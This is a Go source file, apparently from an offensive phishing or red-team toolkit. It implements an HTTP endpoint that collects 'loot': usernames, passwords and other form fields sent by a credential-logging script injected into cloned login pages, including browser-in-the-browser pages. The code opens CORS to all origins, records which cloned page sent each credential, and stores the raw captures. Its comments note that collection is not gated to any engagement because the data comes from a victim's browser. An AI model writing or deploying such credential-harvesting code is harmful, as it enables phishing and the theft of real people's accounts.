package main

// POST /api/loginclone/loot — receives credentials from the injected Login Clone
// credential logger script (the snippet in graph.gohtml that fires on form submit).
//
// NOT engagement-gated for the POST: the loot comes from a victim's browser, which
// has no engagement context. When a store is available the credential is persisted
// as a Finding (collector: "loginclone"); when it is not, the credential is still
// audit-logged so the operator sees it.
//
// CORS: the loot originates from a different origin (the cloned page served by BITB
// or a standalone host), so the endpoint is wide-open (Access-Control-Allow-Origin: *).

import (
	"encoding/json"
	"io"
	"net/http"
	"strings"

	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/store"
)

func handleLoginCloneLoot(w http.ResponseWriter, r *http.Request) {
	// CORS headers — always, including on errors.
	w.Header().Set("Access-Control-Allow-Origin", "*")
	w.Header().Set("Access-Control-Allow-Methods", "POST, OPTIONS")
	w.Header().Set("Access-Control-Allow-Headers", "Content-Type")

	// Preflight.
	if r.Method == http.MethodOptions {
		w.WriteHeader(http.StatusNoContent)
		return
	}

	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST")
		return
	}

	// Accept any JSON object — username, password, plus extras.
	raw, err := io.ReadAll(io.LimitReader(r.Body, 1<<20)) // 1 MiB cap
	if err != nil {
		writeErr(w, http.StatusBadRequest, "read body: "+err.Error())
		return
	}
	var fields map[string]interface{}
	if err := json.Unmarshal(raw, &fields); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}

	// Extract a preview (the username, if present).
	preview := ""
	if u, ok := fields["username"]; ok {
		if s, ok := u.(string); ok {
			preview = s
		}
	}

	// Source: the Referer header tells us which cloned page sent this.
	source := r.Referer()

	// Sanitised source for audit (strip query params, cap length).
	sanitized := source
	if i := strings.IndexByte(sanitized, '?'); i >= 0 {
		sanitized = sanitized[:i]
	}
	if len(sanitized) > 200 {
		sanitized = sanitized[:200] + "…"
	}

	// Audit log — always, even when no store is open.
	if auditLog != nil {
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()
		auditLog.Log(audit.EventExternalTool, peer,
			"loginclone loot received", "source="+sanitized)
	}

	// Persist as a Finding when a store is available.
	if s := getStore(); s != nil {
		_ = s.AddFinding(store.Finding{
			Collector: "loginclone",
			Type:      "credential",
			Preview:   preview,
			Value:     string(raw),
			Source:    source,
		})
	}

	writeJSON(w, map[string]bool{"ok": true})
}
